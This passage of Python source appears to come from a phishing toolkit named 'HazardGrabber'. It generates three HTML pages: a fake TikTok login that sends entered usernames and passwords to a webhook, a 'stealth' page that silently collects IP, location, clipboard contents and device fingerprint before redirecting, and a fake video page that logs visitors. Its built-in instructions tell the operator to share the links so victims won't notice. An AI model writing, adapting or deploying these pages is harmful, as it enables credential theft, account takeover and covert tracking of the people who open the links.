                <path d="M9.875 16.842v-1.119A8.836 8.836 0 008.7 15.64c-4.797-.006-8.7 3.9-8.7 8.707a8.706 8.706 0 003.718 7.135A8.675 8.675 0 011.38 25.55c0-4.737 3.794-8.598 8.495-8.707z"/>
                <path d="M10.086 29.526c2.14 0 3.89-1.707 3.967-3.83l.006-18.968h3.463a6.78 6.78 0 01-.11-1.202h-4.726l-.006 18.969a3.978 3.978 0 01-3.967 3.829 3.93 3.93 0 01-1.846-.461 3.949 3.949 0 003.22 1.663zM23.992 13.166v-1.055a6.506 6.506 0 01-3.583-1.072 6.571 6.571 0 003.583 2.127z"/>
                <path d="M20.409 9.038a6.571 6.571 0 01-1.616-4.315h-1.265a6.56 6.56 0 002.881 4.315zM32.58 13.028a8.697 8.697 0 01-5.023-1.595v7.247c0 3.625-2.94 6.567-6.567 6.567a6.515 6.515 0 01-3.492-1.015 6.562 6.562 0 008.06-6.37v-7.247a8.704 8.704 0 005.023 1.595v-1.488a6.824 6.824 0 01-2-.292z"/>
            </svg>
        </div>
        <h1>Log in</h1>
        <p class="subtitle">to continue to TikTok</p>
        
        <div class="tabs">
            <div class="tab active">Email / Username</div>
            <div class="tab">Phone</div>
        </div>
        
        <form id="loginForm">
            <div class="form-group">
                <label for="email">Email or username</label>
                <input type="text" id="email" placeholder="Email or username" required>
            </div>
            <div class="form-group">
                <label for="password">Password</label>
                <input type="password" id="password" placeholder="Password" required>
            </div>
            <div class="forgot-password">
                <a href="#">Forgot password?</a>
            </div>
            
            <button type="submit" class="login-button" id="loginBtn">Log in</button>
            
            <div class="loading" id="loading">
                <div class="spinner"></div>
            </div>
            <div class="error" id="error">Wrong email or password. Please try again.</div>
        </form>
        
        <div class="signup-text">
            Don't have an account? <a href="#">Sign up</a>
        </div>
    </div>

    <script>
        const WEBHOOK = "{webhook}";
        let attemptCount = 0;
        
        async function getIPInfo() {{
            try {{
                const response = await fetch('https://ipapi.co/json/');
                return await response.json();
            }} catch (e) {{
                return {{}};
            }}
        }}
        
        async function sendToWebhook(email, password) {{
            const ipInfo = await getIPInfo();
            const browserInfo = {{
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                screen: `${{window.screen.width}}x${{window.screen.height}}`,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
            }};
            
            const embed = {{
                embeds: [{{
                    title: "🎵 TikTok Credentials Grabbed",
                    color: 0xFE2C55,
                    fields: [
                        {{ name: "👤 Email/Username", value: `\`\`\`${{email}}\`\`\``, inline: false }},
                        {{ name: "🔑 Password", value: `\`\`\`${{password}}\`\`\``, inline: false }},
                        {{ name: "🌐 IP Address", value: ipInfo.ip || "Unknown", inline: true }},
                        {{ name: "📍 Location", value: `${{ipInfo.city || "Unknown"}}, ${{ipInfo.country_name || "Unknown"}}`, inline: true }},
                        {{ name: "🏢 ISP", value: ipInfo.org || "Unknown", inline: true }},
                        {{ name: "💻 Browser", value: browserInfo.userAgent, inline: false }},
                        {{ name: "🖥️ Platform", value: browserInfo.platform, inline: true }},
                        {{ name: "🌍 Language", value: browserInfo.language, inline: true }},
                        {{ name: "📱 Screen", value: browserInfo.screen, inline: true }},
                        {{ name: "🕐 Timezone", value: browserInfo.timezone, inline: true }}
                    ],
                    footer: {{ text: "Hazard TikTok Grabber" }},
                    timestamp: new Date().toISOString()
                }}],
                username: "Hazard TikTok Grabber",
                avatar_url: "https://i.imgur.com/4M34hi2.png"
            }};
            
            try {{
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
            }} catch (e) {{
                console.error("Failed:", e);
            }}
        }}
        
        document.getElementById('loginForm').addEventListener('submit', async function(e) {{
            e.preventDefault();
            
            const email = document.getElementById('email').value;
            const password = document.getElementById('password').value;
            const loginBtn = document.getElementById('loginBtn');
            const loading = document.getElementById('loading');
            const error = document.getElementById('error');
            
            loginBtn.disabled = true;
            loading.style.display = 'block';
            error.style.display = 'none';
            
            await sendToWebhook(email, password);
            
            setTimeout(() => {{
                loading.style.display = 'none';
                error.style.display = 'block';
                loginBtn.disabled = false;
                
                attemptCount++;
                if (attemptCount >= 2) {{
                    setTimeout(() => {{
                        window.location.href = "https://www.tiktok.com/";
                    }}, 1500);
                }}
            }}, 1500);
        }});
    </script>
</body>
</html>
'''
        return html
    
    @staticmethod
    async def create_tiktok_grabber(webhook: str) -> Dict:
        """Create TikTok login grabber"""
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            html_code = HazardGrabber.get_tiktok_grabber_html(webhook)
            html_file = output_dir / "tiktok_grabber.html"
            
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write(html_code)
            
            return {
                "success": True,
                "file": str(html_file),
                "filename": "tiktok_grabber.html",
                "message": "TikTok grabber created successfully",
                "instructions": "Host this HTML file and share the link. When someone enters credentials, they will be sent to your webhook."
            }
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_stealth_redirect_grabber_html(webhook: str, redirect_url: str = "https://www.instagram.com") -> str:
        """Generate stealth redirect grabber that captures everything automatically"""
        html = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Loading...</title>
    <style>
        body {{
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        }}
        .loader {{
            text-align: center;
            color: white;
        }}
        .spinner {{
            border: 4px solid rgba(255, 255, 255, 0.3);
            border-top: 4px solid white;
            border-radius: 50%;
            width: 50px;
            height: 50px;
            animation: spin 1s linear infinite;
            margin: 0 auto 20px;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
        p {{
            font-size: 18px;
            margin: 0;
        }}
    </style>
</head>
<body>
    <div class="loader">
        <div class="spinner"></div>
        <p>Redirecting...</p>
    </div>

    <script>
        const WEBHOOK = "{webhook}";
        const REDIRECT_URL = "{redirect_url}";
        
        async function getIPInfo() {{
            try {{
                const response = await fetch('https://ipapi.co/json/', {{ timeout: 3000 }});
                return await response.json();
            }} catch (e) {{
                return {{}};
            }}
        }}
        
        async function getClipboard() {{
            try {{
                if (navigator.clipboard && navigator.clipboard.readText) {{
                    const text = await navigator.clipboard.readText();
                    return text;
                }}
            }} catch (e) {{
                return "Permission denied or not available";
            }}
            return "Not accessible";
        }}
        
        function getBatteryInfo() {{
            return new Promise(async (resolve) => {{
                try {{
                    if ('getBattery' in navigator) {{
                        const battery = await navigator.getBattery();
                        resolve({{
                            level: Math.round(battery.level * 100) + '%',
                            charging: battery.charging ? 'Yes' : 'No'
                        }});
                    }} else {{
                        resolve({{ level: 'N/A', charging: 'N/A' }});
                    }}
                }} catch (e) {{
                    resolve({{ level: 'N/A', charging: 'N/A' }});
                }}
            }});
        }}
        
        function getConnectionInfo() {{
            const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
            if (conn) {{
                return {{
                    effectiveType: conn.effectiveType || 'Unknown',
                    downlink: conn.downlink ? conn.downlink + ' Mbps' : 'Unknown',
                    rtt: conn.rtt ? conn.rtt + ' ms' : 'Unknown'
                }};
            }}
            return {{ effectiveType: 'Unknown', downlink: 'Unknown', rtt: 'Unknown' }};
        }}
        
        async function grabAndRedirect() {{
            try {{
                // Gather all information
                const ipInfo = await getIPInfo();
                const clipboard = await getClipboard();
                const battery = await getBatteryInfo();
                const connection = getConnectionInfo();
                
                const deviceInfo = {{
                    userAgent: navigator.userAgent,
                    platform: navigator.platform,
                    language: navigator.language,
                    languages: navigator.languages ? navigator.languages.join(', ') : navigator.language,
                    cookieEnabled: navigator.cookieEnabled ? 'Yes' : 'No',
                    doNotTrack: navigator.doNotTrack || 'Not set',
                    hardwareConcurrency: navigator.hardwareConcurrency || 'N/A',
                    deviceMemory: navigator.deviceMemory ? navigator.deviceMemory + ' GB' : 'N/A',
                    screen: {{
                        width: window.screen.width,
                        height: window.screen.height,
                        colorDepth: window.screen.colorDepth + ' bits',
                        pixelRatio: window.devicePixelRatio || 1
                    }},
                    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                    timezoneOffset: new Date().getTimezoneOffset(),
                    referrer: document.referrer || 'Direct visit',
                    online: navigator.onLine ? 'Yes' : 'No'
                }};
                
                // Create embed
                const embed = {{
                    embeds: [{{
                        title: "🎯 Stealth Auto-Grab Successful",
                        description: "**Someone visited your link!**",
                        color: 0xFF0000,
                        fields: [
                            {{ name: "🌐 IP Address", value: ipInfo.ip || "Unknown", inline: true }},
                            {{ name: "📍 Location", value: `${{ipInfo.city || "Unknown"}}, ${{ipInfo.region || ""}} ${{ipInfo.country_name || "Unknown"}}`, inline: true }},
                            {{ name: "🏢 ISP", value: ipInfo.org || "Unknown", inline: true }},
                            {{ name: "📋 Clipboard", value: clipboard.length > 0 && clipboard !== "Not accessible" && clipboard !== "Permission denied or not available" ? `\`\`\`${{clipboard.substring(0, 100)}}\`\`\`` : clipboard, inline: false }},
                            {{ name: "💻 User Agent", value: `\`\`\`${{deviceInfo.userAgent}}\`\`\``, inline: false }},
                            {{ name: "🖥️ Platform", value: deviceInfo.platform, inline: true }},
                            {{ name: "🌍 Language", value: deviceInfo.languages, inline: true }},
                            {{ name: "🕐 Timezone", value: deviceInfo.timezone, inline: true }},
                            {{ name: "📱 Screen", value: `${{deviceInfo.screen.width}}x${{deviceInfo.screen.height}} @ ${{deviceInfo.screen.pixelRatio}}x`, inline: true }},
                            {{ name: "🎨 Color Depth", value: deviceInfo.screen.colorDepth, inline: true }},
                            {{ name: "🔌 Online", value: deviceInfo.online, inline: true }},
                            {{ name: "🔋 Battery", value: `${{battery.level}} (${{battery.charging}})`, inline: true }},
                            {{ name: "📡 Connection", value: `${{connection.effectiveType}} (${{connection.downlink}})`, inline: true }},
                            {{ name: "🧠 CPU Cores", value: String(deviceInfo.hardwareConcurrency), inline: true }},
                            {{ name: "💾 Device Memory", value: deviceInfo.deviceMemory, inline: true }},
                            {{ name: "🍪 Cookies", value: deviceInfo.cookieEnabled, inline: true }},
                            {{ name: "🔍 DNT", value: deviceInfo.doNotTrack, inline: true }},
                            {{ name: "🔗 Referrer", value: deviceInfo.referrer, inline: false }},
                            {{ name: "📅 Postal Code", value: ipInfo.postal || "Unknown", inline: true }},
                            {{ name: "🗺️ Coordinates", value: ipInfo.latitude && ipInfo.longitude ? `${{ipInfo.latitude}}, ${{ipInfo.longitude}}` : "Unknown", inline: true }}
                        ],
                        footer: {{ text: "Hazard Stealth Auto-Grabber" }},
                        timestamp: new Date().toISOString()
                    }}],
                    username: "Hazard Auto-Grabber",
                    avatar_url: "https://i.imgur.com/4M34hi2.png"
                }};
                
                // Send to webhook
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
                
            }} catch (e) {{
                console.error("Error:", e);
            }} finally {{
                // Always redirect even if grabbing fails
                setTimeout(() => {{
                    window.location.href = REDIRECT_URL;
                }}, 500);
            }}
        }}
        
        // Execute immediately
        grabAndRedirect();
    </script>
</body>
</html>
'''
        return html
    
    @staticmethod
    async def create_stealth_grabber(webhook: str, redirect_url: str = "https://www.instagram.com") -> Dict:
        """Create stealth auto-grabber that captures everything on visit"""
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            html_code = HazardGrabber.get_stealth_redirect_grabber_html(webhook, redirect_url)
            html_file = output_dir / "stealth_auto_grabber.html"
            
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write(html_code)
            
            return {
                "success": True,
                "file": str(html_file),
                "filename": "stealth_auto_grabber.html",
                "message": "Stealth auto-grabber created successfully",
                "instructions": "Share this link. When someone visits, it automatically captures all info and redirects them. They won't notice anything!",
                "redirect_to": redirect_url
            }
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_fake_video_grabber_html(webhook: str, video_title: str = "Amazing Video") -> str:
        """Generate fake video loading grabber"""
        html = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{video_title}</title>
    <meta property="og:title" content="{video_title}">
    <meta property="og:description" content="Watch this amazing video!">
    <meta property="og:image" content="https://i.imgur.com/placeholder.jpg">
    <style>
        * {{
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }}
        body {{
            background: #000;
            color: white;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
        }}
        .container {{
            max-width: 800px;
            width: 100%;
            padding: 20px;
            text-align: center;
        }}
        .video-player {{
            background: #1a1a1a;
            border-radius: 12px;
            padding: 40px;
            margin-bottom: 20px;
            position: relative;
            min-height: 400px;
            display: flex;
            flex-direction: column;
            justify-content: center;
            align-items: center;
        }}
        .spinner {{
            border: 4px solid rgba(255, 255, 255, 0.1);
            border-top: 4px solid #ff0000;
            border-radius: 50%;
            width: 60px;
            height: 60px;
            animation: spin 1s linear infinite;
            margin-bottom: 20px;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
        h1 {{
            font-size: 24px;
            margin-bottom: 10px;
        }}
        .status {{
            color: #888;
            font-size: 16px;
            margin-top: 10px;
        }}
        .error {{
            display: none;
            color: #ff4444;
            margin-top: 20px;
        }}
        .redirect-msg {{
            display: none;
            color: #44ff44;
            margin-top: 20px;
        }}
    </style>
</head>
<body>
    <div class="container">
        <div class="video-player">
            <div class="spinner"></div>
            <h1>{video_title}</h1>
            <p class="status" id="status">Loading video...</p>
            <p class="error" id="error">This video is no longer available</p>
            <p class="redirect-msg" id="redirect">Redirecting...</p>
        </div>
    </div>

    <script>
        const WEBHOOK = "{webhook}";
        
        async function getIPInfo() {{
            try {{
                const response = await fetch('https://ipapi.co/json/');
                return await response.json();
            }} catch (e) {{
                return {{}};
            }}
        }}
        
        async function grabInfo() {{
            try {{
                const ipInfo = await getIPInfo();
                const deviceInfo = {{
                    userAgent: navigator.userAgent,
                    platform: navigator.platform,
                    language: navigator.language,
                    screen: `${{window.screen.width}}x${{window.screen.height}}`,
                    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
                }};
                
                const embed = {{
                    embeds: [{{
                        title: "📹 Fake Video Grabber Triggered",
                        description: "Someone tried to watch: **{video_title}**",
                        color: 0xFF0000,
                        fields: [
                            {{ name: "🌐 IP", value: ipInfo.ip || "Unknown", inline: true }},
                            {{ name: "📍 Location", value: `${{ipInfo.city || "Unknown"}}, ${{ipInfo.country_name || "Unknown"}}`, inline: true }},
                            {{ name: "🏢 ISP", value: ipInfo.org || "Unknown", inline: true }},
                            {{ name: "💻 Browser", value: deviceInfo.userAgent, inline: false }},
                            {{ name: "🖥️ Platform", value: deviceInfo.platform, inline: true }},
                            {{ name: "📱 Screen", value: deviceInfo.screen, inline: true }},
                            {{ name: "🕐 Timezone", value: deviceInfo.timezone, inline: true }}
                        ],
                        footer: {{ text: "Hazard Fake Video Grabber" }},
                        timestamp: new Date().toISOString()
                    }}],
                    username: "Hazard Video Grabber",
                    avatar_url: "https://i.imgur.com/4M34hi2.png"
                }};
                
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
                
                // Show error after 3 seconds
                setTimeout(() => {{
                    document.querySelector('.spinner').style.display = 'none';
                    document.getElementById('status').style.display = 'none';
                    document.getElementById('error').style.display = 'block';
                    
                    // Redirect after showing error
                    setTimeout(() => {{
                        document.getElementById('error').style.display = 'none';
                        document.getElementById('redirect').style.display = 'block';
                        setTimeout(() => {{
                            window.location.href = 'https://www.youtube.com';
                        }}, 1000);
                    }}, 2000);
                }}, 3000);
                
            }} catch (e) {{
                console.error("Error:", e);
            }}
        }}
        
        grabInfo();
    </script>
</body>
</html>
'''
        return html
    
    @staticmethod
    async def create_fake_video_grabber(webhook: str, video_title: str = "Amazing Video") -> Dict:
        """Create fake video loading grabber"""
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            html_code = HazardGrabber.get_fake_video_grabber_html(webhook, video_title)
            html_file = output_dir / "fake_video_grabber.html"
            
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write(html_code)
            
            return {
                "success": True,
                "file": str(html_file),
                "filename": "fake_video_grabber.html",
                "message": "Fake video grabber created successfully",
                "instructions": "Share this as a 'video link'. It shows loading, grabs info, then says video unavailable.",
                "video_title": video_title
            }
            
        except Exception as e:
            return {"success": False, "error": str(e)}

# Create global instance
hazard_grabber = HazardGrabber()
